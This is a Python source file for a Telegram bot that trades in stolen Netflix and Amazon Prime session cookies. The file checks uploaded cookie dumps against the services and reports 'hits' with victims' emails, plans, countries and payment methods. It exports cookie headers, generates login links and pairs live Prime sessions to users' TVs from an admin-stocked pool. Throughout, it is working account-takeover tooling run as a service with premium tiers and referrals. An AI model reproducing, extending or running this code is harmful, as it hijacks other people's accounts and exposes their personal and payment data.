            f"✅ <b>HIT {ok}/{total}</b>\n"
            f"<blockquote>⬛⬛⬛⬛⬛⬛⬛⬛⬛⬛⬛⬛⬛⬛⬛⬛</blockquote>\n"
            f"📧 <b>Email</b>  <code>{h.get('email')}</code>\n"
            f"{picon} <b>Plan</b>  <b>{h.get('plan')}</b>{extra}  ·  <code>{h.get('country')}</code>\n"
            f"👤 <b>Name</b>  {h.get('name') or '—'}  ·  💰 <b>Price</b>  {h.get('price') or '—'}\n"
            f"💳 <b>Payment</b>  {pay}  ·  🎞 <b>Quality</b>  {h.get('video_quality') or '—'}\n"
            f"<blockquote>⚡ PC · Mobile links below · Expires in ~2 hours</blockquote>",
            reply_markup=markup,
        )
        if i % 5 == 0 or i == total:
            edit_message(chat_id, mid, f"⏳ Links {i}/{total} — ok {ok} fail {fail}")
        time.sleep(0.05)  # soft rate limit

    if lines:
        send_document(
            chat_id,
            "".join(lines).encode("utf-8"),
            "login_links_ALL.txt",
            f"🔗 All accounts: {ok} links, {fail} failed (full TXT)",
        )
        edit_message(
            chat_id, mid,
            f"✅ Done. Links for <b>{ok}</b>/{total} accounts (all posted + full TXT). Fail: {fail}",
        )
    else:
        edit_message(chat_id, mid, "❌ Could not generate any nftokens.")


def send_plan_txt(chat_id, user_id, plan_key):
    with jobs_lock:
        working = (user_jobs.get(user_id) or {}).get("working_results") or []
    lst = [h for h in working if (h.get("plan_key") or "other") == plan_key]
    if not lst:
        send_message(chat_id, "No hits for that plan.")
        return
    buf = io.StringIO()
    for h in lst:
        buf.write(f"Email: {h.get('email')}\nPlan: {h.get('plan')}\nCountry: {h.get('country')}\nExtra: {h.get('extra_members')}\n")
        buf.write(f"Cookie: {cookies_to_header(h['cookies'])}\n\n")
    send_document(chat_id, buf.getvalue().encode(), f"hits_{plan_key}.txt", f"📄 {plan_key} — {len(lst)}")


def send_all_hits_txt(chat_id, user_id):
    with jobs_lock:
        working = (user_jobs.get(user_id) or {}).get("working_results") or []
    if not working:
        send_message(chat_id, "No hits.")
        return
    buf = io.StringIO()
    for h in working:
        buf.write(f"Email: {h.get('email')}\nPlan: {h.get('plan')}\nCountry: {h.get('country')}\nExtra: {h.get('extra_members')}\n")
        buf.write(f"Cookie: {cookies_to_header(h['cookies'])}\n\n")
    send_document(chat_id, buf.getvalue().encode(), "all_hits.txt", f"📄 All hits — {len(working)}")


def handle_document(msg):
    chat_id = msg["chat"]["id"]
    user_id = msg["from"]["id"]
    _doc_username = msg.get("from", {}).get("username", "")
    doc = msg.get("document") or {}
    fname = doc.get("file_name") or "cookies.bin"
    if not any(fname.lower().endswith(ext) for ext in (".zip", ".txt", ".json", ".cookies")):
        send_message(chat_id, "Send .zip / .txt / .json")
        return

    with state_lock:
        st = pending_state.get(user_id) or {}
    if st.get("mode") == "admin_upload_prime" and is_admin(user_id):
        with state_lock:
            pending_state.pop(user_id, None)
        status_mid = send_message(chat_id, "📥 downloading prime file…") or 0
        raw = download_file(doc["file_id"])
        if not raw:
            edit_message(chat_id, status_mid, "❌ download failed")
            return
        threading.Thread(target=admin_upload_prime, args=(chat_id, user_id, raw, fname), daemon=True).start()
        return
    # purify / split modes — download and dispatch, no check job
    if st.get("mode") in ("purify", "split"):
        with state_lock:
            pending_state.pop(user_id, None)
        mode = st["mode"]
        raw = download_file(doc["file_id"])
        if not raw:
            send_message(chat_id, "❌ Download failed.", reply_markup=main_menu_kb(user_id))
            return
        if mode == "purify":
            threading.Thread(target=run_purify_job, args=(chat_id, user_id, raw, fname), daemon=True).start()
        else:
            threading.Thread(target=run_split_job, args=(chat_id, user_id, raw, fname), daemon=True).start()
        return

    to_store = st.get("mode") == "admin_upload" and is_admin(user_id)
    if to_store:
        with state_lock:
            pending_state.pop(user_id, None)

    # ask what to do if not in any mode
    if not to_store and not st.get("mode"):
        with jobs_lock:
            if user_id in user_jobs and not user_jobs[user_id].get("done"):
                send_message(chat_id, "⏳ Job running. Send /cancel")
                return
        # store raw for action selection
        raw = download_file(doc["file_id"])
        if not raw:
            send_message(chat_id, "❌ Download failed.")
            return
        with jobs_lock:
            user_jobs[user_id] = {"done": True, "cancel": False, "working_results": [], "raw": raw, "fname": fname}
        send_message(
            chat_id,
            f"📎 <b>{fname}</b> received.\nWhat do you want to do?",
            reply_markup=kb([
                [btn("🔑 Check", f"doc_check"), btn("✨ Purify", f"doc_purify")],
                [btn("✂️ Split by Plan", f"doc_split")],
                [btn("❌ Cancel", "cancel_action")],
            ]),
        )
        return

    with jobs_lock:
        if user_id in user_jobs and not user_jobs[user_id].get("done"):
            send_message(chat_id, "⏳ Job running. Send /cancel")
            return
        user_jobs[user_id] = {"done": False, "cancel": False, "working_results": []}
    with hits_lock:
        live_hits[user_id] = []

    status_mid = send_message(chat_id, "📥 Downloading…") or 0
    raw = download_file(doc["file_id"])
    if not raw:
        edit_message(chat_id, status_mid, "❌ Download failed")
        with jobs_lock:
            user_jobs.pop(user_id, None)
        return
    # store username for logger
    _check_usernames[user_id] = _doc_username
    threading.Thread(
        target=run_check_job, args=(chat_id, user_id, raw, fname, status_mid, to_store), daemon=True
    ).start()


def handle_callback(cq):
    cq_id = cq["id"]
    data = cq.get("data") or ""
    msg = cq.get("message") or {}
    chat_id = msg.get("chat", {}).get("id")
    user_id = cq.get("from", {}).get("id")
    if not chat_id or not user_id:
        answer_callback(cq_id)
        return
    answer_callback(cq_id)

    # ── file action callbacks (after "what to do?" prompt) ───────────────────
    if data in ("doc_check", "doc_purify", "doc_split"):
        with jobs_lock:
            job = user_jobs.get(user_id) or {}
        raw  = job.get("raw")
        fname = job.get("fname", "cookies.txt")
        if not raw:
            send_message(chat_id, "❌ File expired. Please send it again.")
            return
        with jobs_lock:
            user_jobs[user_id] = {"done": False, "cancel": False, "working_results": []}
        with hits_lock:
            live_hits[user_id] = []
        if data == "doc_check":
            status_mid = send_message(chat_id, "📥 Starting check…") or 0
            threading.Thread(
                target=run_check_job, args=(chat_id, user_id, raw, fname, status_mid, False), daemon=True
            ).start()
        elif data == "doc_purify":
            threading.Thread(target=run_purify_job, args=(chat_id, user_id, raw, fname), daemon=True).start()
        elif data == "doc_split":
            threading.Thread(target=run_split_job, args=(chat_id, user_id, raw, fname), daemon=True).start()
        return

    if data == "live_hits":
        handle_live_hits(chat_id, user_id)
    elif data in ("check_join", "fj_verify"):
        missing = check_force_join(user_id)
        if not missing:
            delete_message(chat_id, message_id)
            send_message(
                chat_id,
                "✅ <b>VERIFIED!</b>\n<blockquote>You're in — use the keyboard below</blockquote>",
                reply_markup=main_menu_kb(user_id),
            )
        else:
            names = ", ".join(ch["name"] for ch in missing)
            answer_callback(cq_id, f"❌ Still not joined: {names[:100]}")
            send_message(
                chat_id,
                "❌ <b>Not joined yet</b>\n"
                f"<blockquote>Still missing: <b>{names}</b>\nJoin all channels then tap ✅ I Joined again</blockquote>",
                reply_markup=join_gate_kb(),
            )
    elif data == "cancel_action" or data == "cancel_tv":
        with state_lock:
            pending_state.pop(user_id, None)
        send_message(chat_id, "Cancelled.", reply_markup=main_menu_kb(user_id))
    elif data.startswith("login:"):
        plan = data.split(":", 1)[1]
        deliver_login(chat_id, user_id, plan)
    elif data.startswith("tvplan:"):
        plan = data.split(":", 1)[1]
        start_tv_wait(chat_id, user_id, plan)
    elif data == "gen_links_batch":
        threading.Thread(target=gen_links_for_results, args=(chat_id, user_id), daemon=True).start()
    elif data.startswith("plan_txt:"):
        send_plan_txt(chat_id, user_id, data.split(":", 1)[1])
    elif data == "all_hits_txt":
        send_all_hits_txt(chat_id, user_id)


def handle_text(chat_id, user_id, text: str, username: str = "", full_name: str = ""):
    t = text.strip()
    with state_lock:
        st = pending_state.get(user_id)
    if st and st.get("mode") == "tv_code":
        handle_tv_code(chat_id, user_id, t, username=username)
        return
    if st and st.get("mode") == "prime_tv_code":
        handle_prime_tv_code(chat_id, user_id, t)
        return
    if st and st.get("mode") == "admin_broadcast" and is_admin(user_id):
        with state_lock:
            pending_state.pop(user_id, None)
        admin_broadcast(chat_id, user_id, t)
        return
    if st and st.get("mode") == "admin_upload_prime" and is_admin(user_id):
        send_message(chat_id, "send a .txt / .zip document with prime cookies")
        return

    # ── /start with optional referral deep-link ─────────────────────────────
    if t.startswith("/start"):
        parts = t.split(None, 1)
        ref_uid = None
        if len(parts) == 2:
            param = parts[1].strip()
            if param.startswith("ref") and param[3:].isdigit():
                ref_uid = int(param[3:])
        handle_start(chat_id, user_id, referrer_uid=ref_uid)
        return

    # ── main keyboard buttons ────────────────────────────────────────────────
    if t == "◀️ Main Menu":
        handle_start(chat_id, user_id)

    # ── NF BOT style buttons ─────────────────────────────────────────────────
    elif t in ("🔎 Check", "🔍 Check Cookies", "🔑 Check"):
        if not user_gate(chat_id, user_id, username, full_name):
            return
        send_message(
            chat_id,
            "📎 <b>Send .txt / .json / .zip cookies.</b>\n"
            "I'll ask what to do with the file.",
        )

    elif t in ("🔄 Purify", "✨ Purify"):
        if not user_gate(chat_id, user_id, username, full_name):
            return
        handle_purify_start(chat_id, user_id)

    elif t in ("🎬 Split", "✂️ Split"):
        if not user_gate(chat_id, user_id, username, full_name):
            return
        handle_split_start(chat_id, user_id)

    elif t in ("🎬 TV Login", "📺 TV Login", "📺 Netflix TV"):
        if not user_gate(chat_id, user_id, username, full_name):
            return
        handle_tv_login_start(chat_id, user_id)

    elif t in ("📍 Get Basic", "🟢 Get Basic"):
        if not user_gate(chat_id, user_id, username, full_name):
            return
        handle_get_plan_direct(chat_id, user_id, "basic", username=username)

    elif t in ("📍 Get Standard", "🟢 Get Standard"):
        if not user_gate(chat_id, user_id, username, full_name):
            return
        handle_get_plan_direct(chat_id, user_id, "standard", username=username)

    elif t in ("📍 Get Premium", "🟢 Get Premium"):
        if not user_gate(chat_id, user_id, username, full_name):
            return
        handle_get_plan_direct(chat_id, user_id, "premium", username=username)

    elif t in ("📊 My Stats", "📊 My Limit"):
        handle_my_stats(chat_id, user_id)

    elif t == "⭐ Premium":
        handle_premium_info(chat_id, user_id)

    elif t in ("··· Help", "❓ Help", "💡 Help", "ℹ️ Help") or t == "/help":
        handle_help(chat_id, user_id)

    elif t in ("💬 Dev", "👨‍💻 Dev"):
        handle_dev(chat_id, user_id)

    # ── legacy buttons (still wired for compatibility) ───────────────────────
    elif t == "🔍 Check Cookies":
        if not user_gate(chat_id, user_id, username, full_name):
            return
        send_message(chat_id, "📎 Send ZIP or TXT/JSON of Netflix cookies now.")
    elif t == "🔗 Get Login":
        if not user_gate(chat_id, user_id, username, full_name):
            return
        handle_get_login_start(chat_id, user_id)
    elif t in ("📺 Netflix TV",):
        if not user_gate(chat_id, user_id, username, full_name):
            return
        handle_tv_login_start(chat_id, user_id)
    elif t in ("📺 Prime TV", "🎯 Prime TV"):
        if not user_gate(chat_id, user_id, username, full_name):
            return
        handle_prime_tv_start(chat_id, user_id)
    elif t == "🔥 Live Hits":
        handle_live_hits(chat_id, user_id)
    elif t in ("📊 My Limit", "📊 My Stats"):
        handle_my_stats(chat_id, user_id)

    # ── admin panel ──────────────────────────────────────────────────────────
    elif t == "🛠 Admin Panel":
        handle_admin_panel(chat_id, user_id)
    elif t in ("📤 Upload Stock", "📤 Upload Netflix"):
        handle_admin_upload_prompt(chat_id, user_id)
    elif t == "📤 Upload Prime":
        if not is_admin(user_id):
            return
        with state_lock:
            pending_state[user_id] = {"mode": "admin_upload_prime"}
        send_message(chat_id, "📤 send prime cookies .txt / .zip")
    elif t == "📣 Broadcast":
        if not is_admin(user_id):
            return
        with state_lock:
            pending_state[user_id] = {"mode": "admin_broadcast"}
        send_message(chat_id, "📣 send broadcast message now")
    elif t in ("📦 Netflix Stats", "📊 Netflix Stats"):
        if is_admin(user_id):
            send_message(chat_id, store_stats(), reply_markup=admin_menu_kb())
    elif t in ("📦 Prime Stats", "📊 Prime Stats"):
        if is_admin(user_id):
            ps = load_prime_store()
            send_message(chat_id, f"📦 prime store: <b>{len(ps)}</b> cookies", reply_markup=admin_menu_kb())
    elif t == "🧹 Clear Netflix":
        handle_clear_store(chat_id, user_id)
    elif t == "🧹 Clear Prime":
        if is_admin(user_id):
            save_prime_store([])
            send_message(chat_id, "🧹 prime store cleared", reply_markup=admin_menu_kb())
    elif t in ("📦 Store Stats", "🧹 Clear Store"):
        if is_admin(user_id):
            if "Stats" in t:
                send_message(chat_id, store_stats(), reply_markup=admin_menu_kb())
            else:
                handle_clear_store(chat_id, user_id)

    # ── admin: premium management ─────────────────────────────────────────────
    elif t.startswith("/addpremium ") and is_admin(user_id):
        parts = t.split()
        if len(parts) == 2 and parts[1].isdigit():
            target = int(parts[1])
            set_premium(target, True)
            send_message(chat_id, f"✅ Premium activated for <code>{target}</code>")
        else:
            send_message(chat_id, "Usage: /addpremium <user_id>")
    elif t.startswith("/rmpremium ") and is_admin(user_id):
        parts = t.split()
        if len(parts) == 2 and parts[1].isdigit():
            target = int(parts[1])
            set_premium(target, False)
            send_message(chat_id, f"✅ Premium removed for <code>{target}</code>")
    elif t.startswith("/addchecks ") and is_admin(user_id):
        parts = t.split()
        if len(parts) == 3 and parts[1].isdigit() and parts[2].isdigit():
            target, amount = int(parts[1]), int(parts[2])
            add_checks(target, amount)
            send_message(chat_id, f"✅ Added <b>{amount}</b> checks to <code>{target}</code>")
        else:
            send_message(chat_id, "Usage: /addchecks <user_id> <amount>")

    # ── cancel / misc ─────────────────────────────────────────────────────────
    elif t.startswith("/cancel"):
        with jobs_lock:
            if user_id in user_jobs:
                user_jobs[user_id]["cancel"] = True
        with state_lock:
            pending_state.pop(user_id, None)
        send_message(chat_id, "🛑 Cancelled.", reply_markup=main_menu_kb(user_id))
    elif t.startswith("/hits"):
        handle_live_hits(chat_id, user_id)
    else:
        if re.fullmatch(r"[A-Za-z0-9]{4,8}", t):
            send_message(chat_id, "Use 📺 TV Login first, then send code.")
        else:
            send_message(chat_id, "Use the keyboard or /start", reply_markup=main_menu_kb(user_id))



def handle_photo(msg: dict):
    chat_id = msg["chat"]["id"]
    user = msg.get("from") or {}
    user_id = user.get("id")
    if not user_id:
        return
    with state_lock:
        st = pending_state.get(user_id) or {}
    if st.get("mode") != "await_proof":
        send_message(chat_id, "<blockquote>send proof only after a login when bot asks</blockquote>")
        return
    photos = msg.get("photo") or []
    if not photos:
        return
    file_id = photos[-1]["file_id"]  # largest
    raw = download_file(file_id)
    if not raw:
        send_message(chat_id, "❌ could not download photo")
        return
    meta = st.get("meta") or {}
    kind = st.get("proof_kind") or "login"
    with state_lock:
        pending_state.pop(user_id, None)
    uname = user.get("username") or ""
    name = ((user.get("first_name") or "") + " " + (user.get("last_name") or "")).strip()
    try:
        forward_proof_to_channel(user_id, uname, name, raw, meta, kind)
    except Exception as e:
        log.error("proof channel: %s", e)
    send_message(
        chat_id,
        "✅ <b>PROOF RECEIVED</b>\n"
        "<blockquote>⬛⬛⬛⬛⬛⬛⬛⬛⬛⬛⬛⬛⬛⬛⬛⬛</blockquote>\n"
        "📸 Screenshot verified — thank you!\n"
        "<blockquote>💎 Enjoy your session</blockquote>",
        reply_markup=main_menu_kb(user_id)
    )


def handle_prime_tv_start(chat_id, user_id):
    store = load_prime_store()
    live = [x for x in store if x.get("alive", True)]
    if not live:
        send_message(chat_id, "❌ <b>NO PRIME STOCK</b>\n<blockquote>⚠️ Admin needs to upload Prime cookies first\nCheck back later or contact support</blockquote>")
        return
    with state_lock:
        pending_state[user_id] = {"mode": "prime_tv_code"}
    send_message(
        chat_id,
        "🎯 <b>PRIME VIDEO TV LOGIN</b>\n"
        "<blockquote>⬛⬛⬛⬛⬛⬛⬛⬛⬛⬛⬛⬛⬛⬛⬛⬛</blockquote>\n"
        "1️⃣ Open <b>Prime Video</b> on your TV\n"
        "2️⃣ Go to <b>Sign In</b> → visit <code>amazon.com/a/code</code>\n"
        "3️⃣ Send the <b>6-character code</b> here\n"
        "<blockquote>Example: <code>Y6ALSY</code> — bot pairs it automatically 🚀</blockquote>",
        reply_markup=kb([[btn("❌ Cancel", "cancel_action")]]),
    )


def handle_prime_tv_code(chat_id, user_id, code: str):
    with state_lock:
        st = pending_state.get(user_id)
    if not st or st.get("mode") != "prime_tv_code":
        return
    code = re.sub(r"[^A-Za-z0-9]", "", code or "").upper()
    if len(code) != 6:
        send_message(chat_id, "❌ need exactly 6 characters")
        return
    mid = send_message(chat_id, "⏳ pairing prime tv…")
    store = load_prime_store()
    winner = None
    dead_ids = []
    for entry in list(store):
        cd = parse_netscape_cookies(entry.get("raw") or "")
        chk = validate_prime_session(cd)
        if not chk.get("valid"):
            dead_ids.append(entry.get("id"))
            continue
        res = pair_prime_smart_tv(cd, code)
        if res.get("success"):
            winner = (entry, res, cd)
            break
        if "expired" in (res.get("error") or "").lower():
            dead_ids.append(entry.get("id"))
            # try next cookie
            continue
        # invalid code — stop
        with state_lock:
            pending_state.pop(user_id, None)
        edit_message(chat_id, mid, f"❌ {res.get('error')}")
        return
    if dead_ids:
        store = [e for e in store if e.get("id") not in dead_ids]
        save_prime_store(store)
    with state_lock:
        pending_state.pop(user_id, None)
    if not winner:
        edit_message(chat_id, mid, "❌ no live prime cookie could pair this code")
        return
    entry, res, cd = winner
    det = fetch_prime_subscription(cd)
    edit_message(
        chat_id, mid,
        f"✅ <b>PRIME TV ACTIVATED!</b>\n"
        f"<blockquote>⬛⬛⬛⬛⬛⬛⬛⬛⬛⬛⬛⬛⬛⬛⬛⬛</blockquote>\n"
        f"📺 <b>Device</b>  {res.get('device') or 'Smart TV'}\n"
        f"🎯 <b>Plan</b>  <b>{det.get('plan')}</b>\n"
        f"🌍 <b>Country</b>  <code>{det.get('country')}</code>\n"
        f"💳 <b>Payment</b>  {det.get('payment_method') or '—'}\n"
        f"<blockquote>🎬 Open Prime Video on your TV — you're now signed in</blockquote>",
    )
    request_proof(chat_id, user_id, "prime_tv", {
        "email": det.get("account_name") or entry.get("label"),
        "plan": det.get("plan"),
        "country": det.get("country"),
        "expires": "tv session",
    })


def admin_upload_prime(chat_id, user_id, file_bytes, fname):
    accounts = []
    name = (fname or "").lower()
    try:
        if name.endswith(".zip"):
            import io as _io
            with zipfile.ZipFile(_io.BytesIO(file_bytes)) as zf:
                for info in zf.infolist():
                    if info.is_dir():
                        continue
                    base = os.path.basename(info.filename)
                    if not base or base.startswith("."):
                        continue
                    try:
                        raw = zf.read(info)
                        text = raw.decode("utf-8", errors="ignore")
                        found = extract_prime_accounts_from_text(text, base)
                        if not found and _prime_keys_present(text):
                            found = [{"raw": normalize_to_netscape(text), "label": base}]
                        accounts.extend(found)
                    except Exception:
                        pass
        else:
            text = file_bytes.decode("utf-8", errors="ignore")
            accounts = extract_prime_accounts_from_text(text, fname)
            if not accounts and _prime_keys_present(text):
                accounts = [{"raw": normalize_to_netscape(text), "label": fname}]
    except Exception as e:
        send_message(chat_id, f"❌ read error: {e}")
        return

    if not accounts:
        send_message(
            chat_id,
            "❌ <b>no prime cookies found</b>\n"
            "<blockquote>file needs amazon cookies with one of:\n"
            "at-main · at-main-av · session-token · ubid-main\n"
            "formats: netscape txt · header · json · zip of those</blockquote>",
        )
        return

    mid = send_message(chat_id, f"⏳ checking <b>{len(accounts)}</b> prime cookie set(s)…")
    store = load_prime_store()
    seen = {e.get("ubid") for e in store if e.get("ubid")}
    added = dead = dup = 0
    for a in accounts:
        cd = parse_netscape_cookies(a["raw"])
        if not cd:
            # try header parse
            cd = {}
            for part in re.split(r"[;\n]", a["raw"]):
                if "=" in part:
                    k, _, v = part.partition("=")
                    k, v = k.strip(), v.strip()
                    if k and not k.startswith("#"):
                        cd[k] = v
        chk = validate_prime_session(cd)
        if not chk.get("valid"):
            dead += 1
            continue
        det = fetch_prime_subscription(cd)
        ubid = det.get("ubid") or cd.get("ubid-main-av") or cd.get("ubid-main") or ""
        if ubid and ubid in seen:
            dup += 1
            continue
        if ubid:
            seen.add(ubid)
        store.append({
            "id": hashlib.md5((a["raw"][:400]).encode("utf-8", errors="ignore")).hexdigest()[:16],
            "raw": a["raw"] if "\t" in a["raw"] else normalize_to_netscape(a["raw"]),
            "label": a.get("label"),
            "plan": det.get("plan"),
            "country": det.get("country"),
            "ubid": ubid,
            "alive": True,
            "is_subscribed": det.get("is_subscribed"),
            "payment": det.get("payment_method"),
            "added": datetime.utcnow().isoformat() + "Z",
        })
        added += 1
    save_prime_store(store)
    edit_message(
        chat_id, mid,
        f"✅ <b>prime stock update</b>\n"
        f"<blockquote>added: {added}\ndead: {dead}\nduplicate: {dup}\ntotal store: {len(store)}</blockquote>",
        reply_markup=admin_menu_kb(),
    )



def admin_broadcast(chat_id, user_id, text: str):
    uids = all_user_ids()
    if not uids:
        send_message(chat_id, "no users tracked yet")
        return
    mid = send_message(chat_id, f"📣 <b>Broadcasting</b> to <b>{len(uids)}</b> users…")
    ok = fail = 0
    for uid in uids:
        j = api("sendMessage", {
            "chat_id": uid,
            "text": f"📢 <b>ANNOUNCEMENT</b>\n<blockquote>⬛⬛⬛⬛⬛⬛⬛⬛⬛⬛⬛⬛⬛⬛⬛⬛</blockquote>\n\n{text}"[:4000],
            "parse_mode": "HTML",
            "disable_web_page_preview": True,
        })
        if j.get("ok"):
            ok += 1
        else:
            fail += 1
        time.sleep(0.05)
    edit_message(chat_id, mid, f"✅ <b>BROADCAST COMPLETE</b>\n<blockquote>✅ Delivered: <b>{ok}</b>  ·  ❌ Failed: <b>{fail}</b></blockquote>")


def process_update(upd):
    try:
        if "callback_query" in upd:
            handle_callback(upd["callback_query"])
            return
        msg = upd.get("message") or upd.get("edited_message")
        if not msg:
            return
        user = msg.get("from") or {}
        user_id = user.get("id")
        chat_id = msg.get("chat", {}).get("id")
        if not user_id or not chat_id:
            return
        uname = user.get("username") or ""
        fname = ((user.get("first_name") or "") + " " + (user.get("last_name") or "")).strip()
        # always track; gate blocks non-admin actions except /start text path
        track_user(user_id, uname, fname)
        if msg.get("photo"):
            handle_photo(msg)
            return
        if msg.get("document"):
            if not is_admin(user_id) and not user_gate(chat_id, user_id, uname, fname):
                return
            handle_document(msg)
            return
        if msg.get("text"):
            handle_text(chat_id, user_id, msg["text"], uname, fname)
    except Exception as e:
        log.exception("update: %s", e)


def main():
    me = api("getMe")
    if not me.get("ok"):
        print("Invalid token", me)
        raise SystemExit(1)
    log.info("Bot @%s online", me["result"].get("username"))
    api("setMyCommands", {"commands": [
        {"command": "start", "description": "Main menu"},
        {"command": "hits", "description": "Live hits"},
        {"command": "cancel", "description": "Cancel job"},
        {"command": "help", "description": "Help"},
    ]})
    offset = 0
    log.info("Polling…")
    while True:
        try:
            j = api("getUpdates", {
                "offset": offset, "timeout": 30,
                "allowed_updates": ["message", "callback_query"],
            }, timeout=40)
            if not j.get("ok"):
                time.sleep(2)
                continue
            for upd in j.get("result") or []:
                offset = upd["update_id"] + 1
                process_update(upd)
        except KeyboardInterrupt:
            break
        except Exception as e:
            log.error("poll: %s", e)
            time.sleep(3)


if __name__ == "__main__":
    main()
